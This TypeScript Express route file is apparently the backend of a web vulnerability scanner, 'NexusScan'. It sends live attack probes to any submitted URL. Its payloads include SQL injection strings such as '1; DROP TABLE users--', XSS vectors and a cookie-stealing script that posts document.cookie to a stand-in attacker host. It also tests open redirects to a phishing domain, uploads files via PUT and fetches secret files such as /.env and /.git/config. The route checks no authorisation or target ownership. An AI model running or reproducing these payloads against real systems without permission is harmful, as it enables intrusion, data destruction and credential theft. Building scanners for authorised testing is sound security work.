import { Router } from "express";

const router = Router();

interface AttackOptions {
  cookies?: string;
  extraHeaders?: Record<string, string>;
  scanId?: string;
}

interface AttackResult {
  vulnerabilityId: string;
  attackType: string;
  success: boolean;
  payloadsUsed: string[];
  evidence: string;
  summary: string;
  responseBody?: string | null;
  responseStatus?: number | null;
  attackUrl?: string | null;
}

export const NEXUS_UA = "NexusScan-PenTest/1.0";

// ─── Fetch helper ─────────────────────────────────────────────────────────────

async function fetchTarget(
  url: string,
  opts: RequestInit & { timeoutMs?: number } = {},
  atk: AttackOptions = {}
): Promise<Response> {
  const { timeoutMs = 10000, ...rest } = opts;
  const controller = new AbortController();
  const tid = setTimeout(() => controller.abort(), timeoutMs);
  const extra: Record<string, string> = {};
  if (atk.cookies) extra["Cookie"] = atk.cookies;
  if (atk.extraHeaders) Object.assign(extra, atk.extraHeaders);
  if (atk.scanId) extra["X-NexusScan"] = atk.scanId;
  try {
    return await fetch(url, {
      signal: controller.signal,
      ...rest,
      headers: {
        "User-Agent": NEXUS_UA,
        Accept: "text/html,application/xhtml+xml,*/*;q=0.8",
        ...extra,
        ...(rest.headers ?? {}),
      },
    });
  } finally {
    clearTimeout(tid);
  }
}

// ─── Curl command builder ─────────────────────────────────────────────────────

function curlCmd(
  url: string,
  opts: {
    method?: string;
    headers?: Record<string, string>;
    body?: string;
    scanId?: string;
  } = {}
): string {
  const { method = "GET", headers = {}, body, scanId } = opts;
  const parts: string[] = [`curl -v`];
  if (method !== "GET") parts.push(`-X ${method}`);
  parts.push(`"${url}"`);
  parts.push(`-H "User-Agent: ${NEXUS_UA}"`);
  if (scanId) parts.push(`-H "X-NexusScan: ${scanId}"`);
  for (const [k, v] of Object.entries(headers)) {
    parts.push(`-H "${k}: ${v}"`);
  }
  if (body) parts.push(`-d '${body}'`);
  return parts.join(" \\\n  ");
}

function truncate(s: string, max = 3000): string {
  return s.length > max ? s.slice(0, max) + `\n\n... [truncated ${s.length - max} chars]` : s;
}

// ─── Individual attack handlers ───────────────────────────────────────────────

async function attackSqlInjection(url: string, atk: AttackOptions): Promise<AttackResult> {
  const parsed = new URL(url);

  const sqliPayloads = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "\" OR \"1\"=\"1",
    "1' AND 1=CONVERT(int,@@version)--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT version(),user(),database()--",
    "'; WAITFOR DELAY '0:0:2'--",
    "1; DROP TABLE users--",
  ];

  const SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "pg_query()", "pg::syntaxerror",
    "ora-", "sqlite_master",
    "microsoft ole db provider for sql server",
    "odbc sql server driver", "sqlstate",
    "mysql_fetch", "db2 sql error",
    "error in your sql",
  ];

  const results: Array<{ payload: string; status: number; excerpt: string; errorFound: string }> = [];

  const testParams = parsed.searchParams.size > 0
    ? [...parsed.searchParams.keys()]
    : ["id", "user", "name", "search", "q", "cat", "page"];

  for (const param of testParams.slice(0, 3)) {
    for (const payload of sqliPayloads) {
      const testUrl = new URL(url);
      testUrl.searchParams.set(param, payload);
      try {
        const res = await fetchTarget(testUrl.toString(), { timeoutMs: 6000 }, atk);
        const body = await res.text();
        const lower = body.toLowerCase();
        const errorFound = SQL_ERRORS.find((e) => lower.includes(e));
        if (errorFound) {
          const idx = lower.indexOf(errorFound);
          const excerpt = body.slice(Math.max(0, idx - 100), idx + 300);
          results.push({ payload, status: res.status, excerpt, errorFound });
        }
      } catch { /* continue */ }
    }
    if (results.length > 0) break;
  }

  if (results.length > 0) {
    const best = results[0];
    return {
      vulnerabilityId: "sql-injection",
      attackType: "SQL Injection — Error-Based",
      success: true,
      payloadsUsed: results.map((r) => r.payload),
      evidence: `SQL error triggered: "${best.errorFound}"\n\nServer response excerpt:\n${best.excerpt}`,
      summary: `Confirmed! The server returned a raw SQL error when the payload "${best.payload}" was injected. A real attacker would use this to dump the database.`,
      responseStatus: best.status,
      attackUrl: (() => {
        const u = new URL(url);
        const p = [...u.searchParams.keys()][0] || testParams[0];
        u.searchParams.set(p, best.payload);
        return u.toString();
      })(),
      responseBody: best.excerpt,
    };
  }

  // No error-based — report negative result clearly
  return {
    vulnerabilityId: "sql-injection",
    attackType: "SQL Injection — Error-Based Probe",
    success: false,
    payloadsUsed: sqliPayloads.slice(0, 4),
    evidence: `No SQL error strings found in responses to ${sqliPayloads.length} payloads across ${testParams.length} parameters. The site may use parameterised queries or return generic error pages.`,
    summary: "No SQL injection confirmed via error-based probing. The endpoint may still be vulnerable to blind SQLi (time-based) but no direct error was exposed.",
    responseStatus: null,
    attackUrl: null,
  };
}

async function attackReflectedXss(url: string, atk: AttackOptions): Promise<AttackResult> {
  const payloads = [
    `<script>alert('XSS-NEXUS')</script>`,
    `"><script>alert(1)</script>`,
    `'><img src=x onerror=alert('XSS')>`,
    `<svg onload=alert('XSS')>`,
    `javascript:alert('XSS')`,
  ];

  const parsed = new URL(url);
  const testParams = parsed.searchParams.size > 0
    ? [...parsed.searchParams.keys()]
    : ["q", "s", "search", "query", "id", "name", "page", "msg", "text", "input"];

  for (const param of testParams.slice(0, 5)) {
    for (const payload of payloads) {
      const testUrl = new URL(url);
      testUrl.searchParams.set(param, payload);
      try {
        const res = await fetchTarget(testUrl.toString(), { timeoutMs: 6000 }, atk);
        const body = await res.text();
        if (body.includes(payload) || body.includes(payload.replace(/"/g, "&quot;").replace(/'/g, "&#39;")) === false && body.includes("<script>alert")) {
          if (body.includes(payload)) {
            const idx = body.indexOf(payload);
            const excerpt = body.slice(Math.max(0, idx - 200), idx + 300);
            return {
              vulnerabilityId: "reflected-xss",
              attackType: "Reflected XSS",
              success: true,
              payloadsUsed: [payload],
              evidence: `Payload reflected unencoded in HTML response.\n\nContext:\n${excerpt}`,
              summary: `Confirmed! The payload "${payload}" was injected into the URL and reflected directly into the HTML without encoding. Any visitor who clicks a crafted link would execute this script in their browser.`,
              responseStatus: res.status,
              attackUrl: testUrl.toString(),
              responseBody: truncate(body, 2000),
            };
          }
        }
      } catch { /* continue */ }
    }
  }

  return {
    vulnerabilityId: "reflected-xss",
    attackType: "Reflected XSS Probe",
    success: false,
    payloadsUsed: payloads,
    evidence: `Tested ${payloads.length} XSS payloads across ${testParams.length} parameters. No unencoded reflection found.`,
    summary: "No reflected XSS confirmed. The application appears to encode output. Check stored XSS and DOM-based XSS manually.",
    responseStatus: null,
    attackUrl: null,
  };
}

async function attackSensitiveFile(url: string, path: string, atk: AttackOptions): Promise<AttackResult> {
  const base = new URL(url);
  const targetUrl = new URL(path, `${base.protocol}//${base.host}`).toString();

  try {
    const res = await fetchTarget(targetUrl, { timeoutMs: 8000, redirect: "manual" }, atk);
    const body = await res.text();
    const accessible = res.status >= 200 && res.status < 300;

    if (accessible) {
      return {
        vulnerabilityId: `sensitive-file-${path.replace(/[^a-z0-9]/gi, "-")}`,
        attackType: "Sensitive File Exposure",
        success: true,
        payloadsUsed: [`GET ${path}`],
        evidence: `HTTP ${res.status} — File is publicly readable.\n\nContent (first 2000 chars):\n${truncate(body, 2000)}`,
        summary: `Confirmed! The file ${path} is publicly accessible. A real attacker just downloaded its contents above. This may contain credentials, API keys, or source code.`,
        responseStatus: res.status,
        attackUrl: targetUrl,
        responseBody: truncate(body, 2000),
      };
    }

    return {
      vulnerabilityId: `sensitive-file-${path.replace(/[^a-z0-9]/gi, "-")}`,
      attackType: "Sensitive File Exposure",
      success: false,
      payloadsUsed: [`GET ${path}`],
      evidence: `HTTP ${res.status} — File returned ${res.status}, not accessible.`,
      summary: `The file ${path} returned HTTP ${res.status} and is not publicly readable.`,
      responseStatus: res.status,
      attackUrl: targetUrl,
    };
  } catch (e) {
    return {
      vulnerabilityId: `sensitive-file-${path.replace(/[^a-z0-9]/gi, "-")}`,
      attackType: "Sensitive File Exposure",
      success: false,
      payloadsUsed: [`GET ${path}`],
      evidence: `Request failed: ${e instanceof Error ? e.message : String(e)}`,
      summary: "Could not reach the target to check file exposure.",
      responseStatus: null,
      attackUrl: targetUrl,
    };
  }
}

async function attackClickjacking(url: string, atk: AttackOptions): Promise<AttackResult> {
  const res = await fetchTarget(url, { timeoutMs: 8000, redirect: "manual" }, atk);
  const xfo = res.headers.get("x-frame-options");
  const csp = res.headers.get("content-security-policy");
  const cspFrameAncestors = csp?.toLowerCase().includes("frame-ancestors");

  if (!xfo && !cspFrameAncestors) {
    const pocHtml = `<!DOCTYPE html>
<html>
<head><title>Clickjacking PoC</title>
<style>
  body { margin: 0; background: #1a1a2e; font-family: monospace; }
  .overlay { position: absolute; top: 0; left: 0; width: 100%; height: 100%;
    z-index: 999; cursor: pointer; opacity: 0; }
  iframe { width: 100%; height: 100vh; border: none; }
  .label { position: fixed; top: 10px; left: 10px; background: red;
    color: white; padding: 8px 12px; z-index: 1000; border-radius: 4px; }
</style></head>
<body>
  <div class="label">CLICKJACKING PoC — iframe over: ${url}</div>
  <div class="overlay" onclick="alert('User clicked the hidden target!')"></div>
  <iframe src="${url}" sandbox="allow-scripts allow-forms allow-same-origin"></iframe>
</body></html>`;

    return {
      vulnerabilityId: "clickjacking",
      attackType: "Clickjacking / UI Redressing",
      success: true,
      payloadsUsed: [`<iframe src="${url}"></iframe>`],
      evidence: `No X-Frame-Options or CSP frame-ancestors header found.\nHeaders received:\n${xfo ? `X-Frame-Options: ${xfo}` : "X-Frame-Options: [NOT SET]"}\n${csp ? `CSP: ${csp.substring(0, 200)}` : "Content-Security-Policy: [NOT SET]"}`,
      summary: `Confirmed! The site can be embedded in an attacker's iframe. A real attack would place your site invisibly underneath a fake button (e.g. "Claim Prize"), tricking users into clicking buttons on your site — transferring funds, deleting accounts, or enabling permissions.`,
      responseStatus: res.status,
      attackUrl: url,
      responseBody: pocHtml,
    };
  }

  return {
    vulnerabilityId: "clickjacking",
    attackType: "Clickjacking",
    success: false,
    payloadsUsed: [`<iframe src="${url}"></iframe>`],
    evidence: `Protection found:\n${xfo ? `X-Frame-Options: ${xfo}` : ""}${cspFrameAncestors ? `\nCSP frame-ancestors: set` : ""}`,
    summary: "The site is protected against clickjacking.",
    responseStatus: res.status,
    attackUrl: null,
  };
}

async function attackCors(url: string, atk: AttackOptions): Promise<AttackResult> {
  const res = await fetchTarget(url, {
    timeoutMs: 8000,
    headers: { "Origin": "https://evil-attacker.com" },
  }, atk);

  const acao = res.headers.get("access-control-allow-origin");
  const acac = res.headers.get("access-control-allow-credentials");

  if (acao === "*" || acao === "https://evil-attacker.com") {
    const body = await res.text();
    return {
      vulnerabilityId: "cors-wildcard",
      attackType: "CORS Misconfiguration Exploit",
      success: true,
      payloadsUsed: [`Origin: https://evil-attacker.com`],
      evidence: `Server responded with:\nAccess-Control-Allow-Origin: ${acao}\nAccess-Control-Allow-Credentials: ${acac ?? "not set"}\n\nResponse body (what attacker receives):\n${truncate(body, 1500)}`,
      summary: `Confirmed! When the request was sent with "Origin: https://evil-attacker.com", the server responded with "Access-Control-Allow-Origin: ${acao}". This means any website can make JavaScript fetch() calls to this URL and read the full response — leaking user data, API responses, or session information.`,
      responseStatus: res.status,
      attackUrl: url,
      responseBody: truncate(body, 1500),
    };
  }

  return {
    vulnerabilityId: "cors-wildcard",
    attackType: "CORS Exploit",
    success: false,
    payloadsUsed: [`Origin: https://evil-attacker.com`],
    evidence: `Access-Control-Allow-Origin: ${acao ?? "[not set]"}`,
    summary: "The server does not allow cross-origin requests from arbitrary origins.",
    responseStatus: res.status,
    attackUrl: null,
  };
}

async function attackTrace(url: string, atk: AttackOptions): Promise<AttackResult> {
  const base = new URL(url);
  const targetUrl = `${base.protocol}//${base.host}`;

  try {
    const res = await fetchTarget(targetUrl, {
      method: "TRACE",
      timeoutMs: 6000,
      headers: { "X-Nexus-Probe": "trace-attack-test", "Cookie": atk.cookies || "test=value" },
    }, {});

    const body = await res.text();
    const found = res.status === 200 && body.toUpperCase().includes("TRACE");

    if (found) {
      return {
        vulnerabilityId: "http-trace",
        attackType: "HTTP TRACE — Cross-Site Tracing",
        success: true,
        payloadsUsed: ["TRACE / HTTP/1.1", "X-Nexus-Probe: trace-attack-test"],
        evidence: `Server echoed back the full TRACE request:\n${body}`,
        summary: `Confirmed! The server echoed back all headers including cookies. Even if cookies are HttpOnly (not readable by JavaScript), TRACE lets an attacker use XMLHttpRequest to invoke TRACE and read the echoed response — bypassing HttpOnly protection and stealing session tokens.`,
        responseStatus: res.status,
        attackUrl: targetUrl,
        responseBody: body,
      };
    }
  } catch { /* fall through */ }

  return {
    vulnerabilityId: "http-trace",
    attackType: "HTTP TRACE",
    success: false,
    payloadsUsed: ["TRACE / HTTP/1.1"],
    evidence: "Server did not return HTTP 200 to a TRACE request.",
    summary: "TRACE method appears to be disabled.",
    responseStatus: null,
    attackUrl: null,
  };
}

async function attackDangerousMethods(url: string, atk: AttackOptions): Promise<AttackResult> {
  const base = new URL(url);
  const targetUrl = `${base.protocol}//${base.host}`;
  const probeFile = "/nexus-probe-test.txt";
  const probeUrl = `${targetUrl}${probeFile}`;

  // First check OPTIONS
  const opts = await fetchTarget(targetUrl, { method: "OPTIONS", timeoutMs: 5000 }, atk);
  const allow = opts.headers.get("allow") || "";
  const putEnabled = /\bPUT\b/.test(allow.toUpperCase());
  const deleteEnabled = /\bDELETE\b/.test(allow.toUpperCase());

  if (!putEnabled && !deleteEnabled) {
    return {
      vulnerabilityId: "dangerous-http-methods",
      attackType: "Dangerous HTTP Methods",
      success: false,
      payloadsUsed: ["OPTIONS /"],
      evidence: `Allow: ${allow || "(not set)"}`,
      summary: "PUT and DELETE are not advertised in the Allow header.",
      responseStatus: opts.status,
      attackUrl: null,
    };
  }

  // Try PUT
  let putResult = "";
  let putStatus = 0;
  try {
    const putRes = await fetchTarget(probeUrl, {
      method: "PUT",
      timeoutMs: 6000,
      headers: { "Content-Type": "text/plain" },
      body: "NexusScan probe file — this file was uploaded to demonstrate a PUT vulnerability. Please delete it.",
    }, atk);
    putStatus = putRes.status;
    putResult = putStatus < 300 ? "PUT SUCCEEDED — file was uploaded!" : `PUT returned HTTP ${putStatus}`;

    if (putStatus < 300) {
      // Try to verify it was written
      const getRes = await fetchTarget(probeUrl, { timeoutMs: 4000 }, atk);
      if (getRes.status < 300) {
        const body = await getRes.text();
        return {
          vulnerabilityId: "dangerous-http-methods",
          attackType: "HTTP PUT File Upload",
          success: true,
          payloadsUsed: [`PUT ${probeFile}`, `GET ${probeFile}`],
          evidence: `PUT ${probeFile} → HTTP ${putStatus}\nGET ${probeFile} → HTTP ${getRes.status}\nFile contents: ${body}`,
          summary: `CRITICAL! A file was successfully uploaded to your server via HTTP PUT at ${probeUrl}. An attacker could upload a web shell (malicious PHP/ASP file) and achieve full remote code execution — running any command on your server.`,
          responseStatus: putStatus,
          attackUrl: probeUrl,
          responseBody: body,
        };
      }
    }
  } catch { /* ignore */ }

  return {
    vulnerabilityId: "dangerous-http-methods",
    attackType: "Dangerous HTTP Methods",
    success: putEnabled || deleteEnabled,
    payloadsUsed: [`OPTIONS /`, putEnabled ? `PUT ${probeFile}` : "", deleteEnabled ? `DELETE ${probeFile}` : ""].filter(Boolean),
    evidence: `Allow: ${allow}\n${putResult || "PUT request failed or returned error status"}`,
    summary: `The server advertises ${[putEnabled && "PUT", deleteEnabled && "DELETE"].filter(Boolean).join(" and ")} in its Allow header. These methods are typically used to upload or delete files — attackers can attempt to upload malicious scripts for remote code execution.`,
    responseStatus: putStatus || opts.status,
    attackUrl: putEnabled ? probeUrl : null,
  };
}

async function attackDirectoryListing(url: string, atk: AttackOptions): Promise<AttackResult> {
  const dirsToCheck = ["/", "/images/", "/uploads/", "/static/", "/files/", "/assets/", "/backup/", "/admin/", "/logs/"];
  const parsed = new URL(url);
  const base = `${parsed.protocol}//${parsed.host}`;

  for (const dir of dirsToCheck) {
    try {
      const testUrl = `${base}${dir}`;
      const res = await fetchTarget(testUrl, { timeoutMs: 6000 }, atk);
      const body = await res.text();
      const markers = ["Index of /", "[PARENTDIR]", "Directory listing for"];
      const marker = markers.find((m) => body.includes(m));

      if (marker) {
        // Extract file list from directory listing
        const fileMatches = [...body.matchAll(/href="([^"?#]+)"/gi)]
          .map((m) => m[1])
          .filter((h) => !h.startsWith("http") && !h.startsWith("?") && h !== "/" && h !== "../");

        return {
          vulnerabilityId: "directory-listing",
          attackType: "Directory Listing Enumeration",
          success: true,
          payloadsUsed: [`GET ${dir}`],
          evidence: `Directory listing found at: ${testUrl}\n\nFiles exposed:\n${fileMatches.slice(0, 30).join("\n")}\n\nRaw listing (excerpt):\n${truncate(body, 1500)}`,
          summary: `Confirmed! The directory ${dir} shows a full file listing. A real attacker would browse all directories to find backup files, source code, database dumps, configuration files, and other sensitive assets.`,
          responseStatus: res.status,
          attackUrl: testUrl,
          responseBody: truncate(body, 1500),
        };
      }
    } catch { /* continue */ }
  }

  return {
    vulnerabilityId: "directory-listing",
    attackType: "Directory Listing",
    success: false,
    payloadsUsed: dirsToCheck.map((d) => `GET ${d}`),
    evidence: `Checked ${dirsToCheck.length} directories. None returned a directory listing.`,
    summary: "No directory listings found. Directory indexing appears to be disabled.",
    responseStatus: null,
    attackUrl: null,
  };
}

async function attackServerDisclosure(url: string, atk: AttackOptions): Promise<AttackResult> {
  const res = await fetchTarget(url, { timeoutMs: 8000, redirect: "manual" }, atk);
  const server = res.headers.get("server") ?? "";
  const xpb = res.headers.get("x-powered-by") ?? "";
  const versionRe = /[\d.]+/;

  const disclosed = (versionRe.test(server) && server) || (versionRe.test(xpb) && xpb);

  if (disclosed) {
    const versionMatch = (server || xpb).match(/[\d]+\.[\d]+(?:\.[\d]+)?/);
    const version = versionMatch?.[0] ?? "unknown";
    const software = server || xpb;

    return {
      vulnerabilityId: "server-version-disclosure",
      attackType: "Version-Based Reconnaissance",
      success: true,
      payloadsUsed: ["GET / (read Server/X-Powered-By headers)"],
      evidence: `Disclosed software:\n${server ? `Server: ${server}` : ""}${xpb ? `\nX-Powered-By: ${xpb}` : ""}\n\nRecommended attacker steps:\n1. Search: site:cve.mitre.org "${software}"\n2. Search: "${software} exploit" on Exploit-DB\n3. Load matching Metasploit module\n4. Launch targeted exploit automatically`,
      summary: `Confirmed! The server reveals "${software}". With version ${version} known, an attacker searches CVE databases for known exploits targeting this exact version and can launch automated attacks using tools like Metasploit — often achieving remote code execution with no further effort.`,
      responseStatus: res.status,
      attackUrl: url,
      responseBody: null,
    };
  }

  return {
    vulnerabilityId: "server-version-disclosure",
    attackType: "Version Disclosure Check",
    success: false,
    payloadsUsed: ["GET / (read headers)"],
    evidence: `Server: ${server || "[not set]"}\nX-Powered-By: ${xpb || "[not set]"}`,
    summary: "No version numbers detected in response headers.",
    responseStatus: res.status,
    attackUrl: null,
  };
}

async function attackOpenRedirect(url: string, atk: AttackOptions): Promise<AttackResult> {
  const maliciousDest = "https://evil-phishing-site.com/fake-login";
  const parsed = new URL(url);
  const testParams = ["redirect", "url", "next", "return", "goto", "r", "dest", "destination", "target", "continue", "forward"];

  for (const param of testParams) {
    const testUrl = new URL(url);
    testUrl.searchParams.set(param, maliciousDest);
    try {
      const res = await fetchTarget(testUrl.toString(), { timeoutMs: 6000, redirect: "manual" }, atk);
      const location = res.headers.get("location") ?? "";
      if ((res.status >= 300 && res.status < 400) && location.includes("evil-phishing-site.com")) {
        return {
          vulnerabilityId: "open-redirect",
          attackType: "Open Redirect — Phishing Chain",
          success: true,
          payloadsUsed: [`${param}=${maliciousDest}`],
          evidence: `Request: GET ${testUrl}\nResponse: HTTP ${res.status} Location: ${location}`,
          summary: `Confirmed! The server redirected to the attacker's domain. An attacker would send victims the link: ${testUrl.toString().replace(maliciousDest, maliciousDest)} — it appears to start with your trusted domain but lands on a fake login page that steals credentials.`,
          responseStatus: res.status,
          attackUrl: testUrl.toString(),
          responseBody: null,
        };
      }
    } catch { /* continue */ }
  }

  return {
    vulnerabilityId: "open-redirect",
    attackType: "Open Redirect Probe",
    success: false,
    payloadsUsed: testParams.map((p) => `${p}=${maliciousDest}`),
    evidence: `Tested ${testParams.length} common redirect parameters. None triggered an external redirect.`,
    summary: "No open redirect confirmed via common parameter names.",
    responseStatus: null,
    attackUrl: null,
  };
}

async function attackNoHttps(url: string): Promise<AttackResult> {
  const parsed = new URL(url);
  if (parsed.protocol !== "http:") {
    return {
      vulnerabilityId: "no-https",
      attackType: "MITM via HTTP Downgrade",
      success: false,
      payloadsUsed: [],
      evidence: "Site uses HTTPS — traffic is encrypted.",
      summary: "The site already uses HTTPS. This attack does not apply.",
      responseStatus: null,
      attackUrl: null,
    };
  }

  try {
    const res = await fetchTarget(url, { timeoutMs: 8000 }, {});
    const body = await res.text();
    const formMatches = [...body.matchAll(/<form[^>]*>[\s\S]*?<\/form>/gi)];
    const inputMatches = [...body.matchAll(/<input[^>]+type=["']?password["']?[^>]*>/gi)];
    const hasLoginForm = inputMatches.length > 0;

    return {
      vulnerabilityId: "no-https",
      attackType: "Plaintext HTTP Interception",
      success: true,
      payloadsUsed: ["Network packet capture on shared network"],
      evidence: `Protocol: HTTP (unencrypted)\nForms found: ${formMatches.length}\nPassword fields found: ${inputMatches.length}\n\nSample of transmitted HTML (what attacker sees on the network):\n${truncate(body, 1000)}`,
      summary: `Confirmed! The site uses plain HTTP. ${hasLoginForm ? "A password input field was found — credentials submitted on this page are transmitted in plaintext and can be read by anyone on the same network (café WiFi, hotel, workplace)." : "All traffic — including cookies, form data, and sensitive content — is transmitted in plaintext and can be intercepted by anyone on the same network."}`,
      responseStatus: res.status,
      attackUrl: url,
      responseBody: truncate(body, 1000),
    };
  } catch (e) {
    return {
      vulnerabilityId: "no-https",
      attackType: "HTTP Interception",
      success: true,
      payloadsUsed: [],
      evidence: `Site uses plain HTTP. Error fetching content: ${e instanceof Error ? e.message : String(e)}`,
      summary: "The site uses unencrypted HTTP. All traffic can be intercepted on shared networks.",
      responseStatus: null,
      attackUrl: url,
    };
  }
}

async function attackCookieSecurity(url: string, atk: AttackOptions): Promise<AttackResult> {
  const res = await fetchTarget(url, { timeoutMs: 8000, redirect: "manual" }, atk);
  const setCookie = res.headers.get("set-cookie") ?? "";
  const lower = setCookie.toLowerCase();
  const noHttpOnly = !lower.includes("httponly");
  const noSecure = !lower.includes("secure");

  if (setCookie && (noHttpOnly || noSecure)) {
    const issues = [noHttpOnly && "HttpOnly missing — JS readable", noSecure && "Secure missing — sent over HTTP"].filter(Boolean);
    return {
      vulnerabilityId: noHttpOnly ? "cookie-no-httponly" : "cookie-no-secure",
      attackType: "Session Cookie Theft",
      success: true,
      payloadsUsed: ["Read Set-Cookie response header", noHttpOnly ? "document.cookie theft via XSS" : "HTTP interception on shared network"],
      evidence: `Cookie detected:\n${setCookie}\n\nIssues:\n${issues.join("\n")}\n\n${noHttpOnly ? "JavaScript attack simulation:\n> document.cookie\n\"" + setCookie.split(";")[0] + "\"" : "Network interception: cookie transmitted in HTTP request headers in plaintext."}`,
      summary: `Confirmed! The cookie ${setCookie.split("=")[0] || "session"} is set ${noHttpOnly ? "without HttpOnly, making it readable by JavaScript. Combined with any XSS, an attacker can run `document.cookie` to steal the session token and log in as any user." : "without the Secure flag, so it is transmitted over plain HTTP connections where it can be intercepted on shared networks."}`,
      responseStatus: res.status,
      attackUrl: url,
      responseBody: null,
    };
  }

  return {
    vulnerabilityId: "cookie-no-httponly",
    attackType: "Cookie Security Check",
    success: false,
    payloadsUsed: ["Read Set-Cookie response header"],
    evidence: setCookie ? `Cookie: ${setCookie}\nAll flags appear set correctly.` : "No Set-Cookie header found in response.",
    summary: setCookie ? "Cookie flags appear correctly configured." : "No cookies were set on this URL.",
    responseStatus: res.status,
    attackUrl: null,
  };
}

async function attackWeakCsp(url: string, atk: AttackOptions): Promise<AttackResult> {
  const res = await fetchTarget(url, { timeoutMs: 8000 }, atk);
  const csp = res.headers.get("content-security-policy");
  const body = await res.text();

  const missing = !csp;
  const unsafeInline = csp?.includes("'unsafe-inline'");

  if (missing || unsafeInline) {
    const xssPayload = `<script>fetch('https://attacker.com/steal?cookie='+document.cookie)</script>`;
    return {
      vulnerabilityId: "weak-csp",
      attackType: "XSS via Missing/Weak CSP",
      success: true,
      payloadsUsed: [xssPayload],
      evidence: `CSP Header: ${csp ?? "[NOT SET]"}\n\n${missing ? "No CSP policy exists." : `CSP contains 'unsafe-inline' — inline scripts are allowed.`}\n\nIf an attacker injects:\n${xssPayload}\n\nThe browser will execute it and send all cookies to the attacker's server.`,
      summary: `${missing ? "No Content Security Policy exists." : "CSP allows 'unsafe-inline' which bypasses script injection protections."} Any XSS vector (stored, reflected, or DOM-based) would allow an attacker to run arbitrary JavaScript — stealing session cookies, capturing keystrokes, or redirecting users to phishing pages.`,
      responseStatus: res.status,
      attackUrl: url,
      responseBody: null,
    };
  }

  return {
    vulnerabilityId: "weak-csp",
    attackType: "CSP Analysis",
    success: false,
    payloadsUsed: ["Analyse Content-Security-Policy header"],
    evidence: `CSP: ${csp}`,
    summary: "A Content Security Policy is set and appears to restrict inline scripts.",
    responseStatus: res.status,
    attackUrl: null,
  };
}

// ─── Attack dispatcher ────────────────────────────────────────────────────────

const SENSITIVE_FILE_MAP: Record<string, string> = {
  "sensitive-file---env": "/.env",
  "sensitive-file---git-config": "/.git/config",
  "sensitive-file---htpasswd": "/.htpasswd",
  "sensitive-file--phpinfo-php": "/phpinfo.php",
  "sensitive-file--backup-zip": "/backup.zip",
  "sensitive-file--backup-sql": "/backup.sql",
  "sensitive-file--phpmyadmin": "/phpmyadmin",
  "sensitive-file--adminer-php": "/adminer.php",
  "sensitive-file--wp-login-php": "/wp-login.php",
  "sensitive-file--server-status": "/server-status",
  "sensitive-file---ds-store": "/.DS_Store",
  "sensitive-file--config-php": "/config.php",
  "sensitive-file---travis-yml": "/.travis.yml",
};

async function dispatchAttack(vulnerabilityId: string, url: string, atk: AttackOptions): Promise<AttackResult> {
  if (vulnerabilityId === "sql-injection") return attackSqlInjection(url, atk);
  if (vulnerabilityId === "reflected-xss") return attackReflectedXss(url, atk);
  if (vulnerabilityId === "clickjacking") return attackClickjacking(url, atk);
  if (vulnerabilityId === "cors-wildcard") return attackCors(url, atk);
  if (vulnerabilityId === "http-trace") return attackTrace(url, atk);
  if (vulnerabilityId === "dangerous-http-methods") return attackDangerousMethods(url, atk);
  if (vulnerabilityId === "directory-listing") return attackDirectoryListing(url, atk);
  if (vulnerabilityId === "server-version-disclosure") return attackServerDisclosure(url, atk);
  if (vulnerabilityId === "open-redirect") return attackOpenRedirect(url, atk);
  if (vulnerabilityId === "no-https") return attackNoHttps(url);
  if (vulnerabilityId === "cookie-no-httponly" || vulnerabilityId === "cookie-no-secure") return attackCookieSecurity(url, atk);
  if (vulnerabilityId === "weak-csp") return attackWeakCsp(url, atk);

  const filePath = SENSITIVE_FILE_MAP[vulnerabilityId];
  if (filePath) return attackSensitiveFile(url, filePath, atk);

  return {
    vulnerabilityId,
    attackType: "Unknown",
    success: false,
    payloadsUsed: [],
    evidence: `No attack module implemented for vulnerability ID: ${vulnerabilityId}`,
    summary: "Attack type not supported.",
    responseStatus: null,
    attackUrl: null,
  };
}

// ─── Curl command builder per attack type ─────────────────────────────────────

function buildCurlForAttack(
  vulnerabilityId: string,
  url: string,
  attackUrl: string | null | undefined,
  cookies: string | undefined,
  scanId: string
): string {
  const target = attackUrl ?? url;
  const cookieHeaders: Record<string, string> = cookies ? { Cookie: cookies } : {};

  if (vulnerabilityId === "http-trace") {
    return curlCmd(new URL(url).origin, { method: "TRACE", headers: { "X-NexusScan-Probe": "trace-test", ...cookieHeaders }, scanId });
  }
  if (vulnerabilityId === "cors-wildcard") {
    return curlCmd(url, { headers: { "Origin": "https://evil-attacker.com", ...cookieHeaders }, scanId });
  }
  if (vulnerabilityId === "dangerous-http-methods") {
    return curlCmd(target, { method: "PUT", headers: { "Content-Type": "text/plain", ...cookieHeaders }, body: "NexusScan probe", scanId });
  }
  return curlCmd(target, { headers: { ...cookieHeaders }, scanId });
}

// ─── Route ────────────────────────────────────────────────────────────────────

router.post("/attack", async (req, res) => {
  const { url, vulnerabilityId, cookies, extraHeaders } = req.body as {
    url?: string; vulnerabilityId?: string;
    cookies?: string; extraHeaders?: Record<string, string>;
  };

  if (!url || typeof url !== "string") {
    res.status(400).json({ error: "url is required" });
    return;
  }
  if (!vulnerabilityId || typeof vulnerabilityId !== "string") {
    res.status(400).json({ error: "vulnerabilityId is required" });
    return;
  }

  const scanId = `NS-${Date.now().toString(36).toUpperCase()}-${Math.random().toString(36).slice(2, 6).toUpperCase()}`;

  try {
    const result = await dispatchAttack(vulnerabilityId, url, { cookies, extraHeaders, scanId });

    const curl = buildCurlForAttack(vulnerabilityId, url, result.attackUrl, cookies, scanId);

    const logSection = `\n\n━━━ FIND THIS IN YOUR HOST LOGS ━━━\nUser-Agent to filter: ${NEXUS_UA}\nScan ID header:       X-NexusScan: ${scanId}\n\nEquivalent curl command:\n${curl}`;

    res.json({ ...result, evidence: result.evidence + logSection });
  } catch (e) {
    res.status(500).json({ error: e instanceof Error ? e.message : "Attack failed" });
  }
});

export default router;
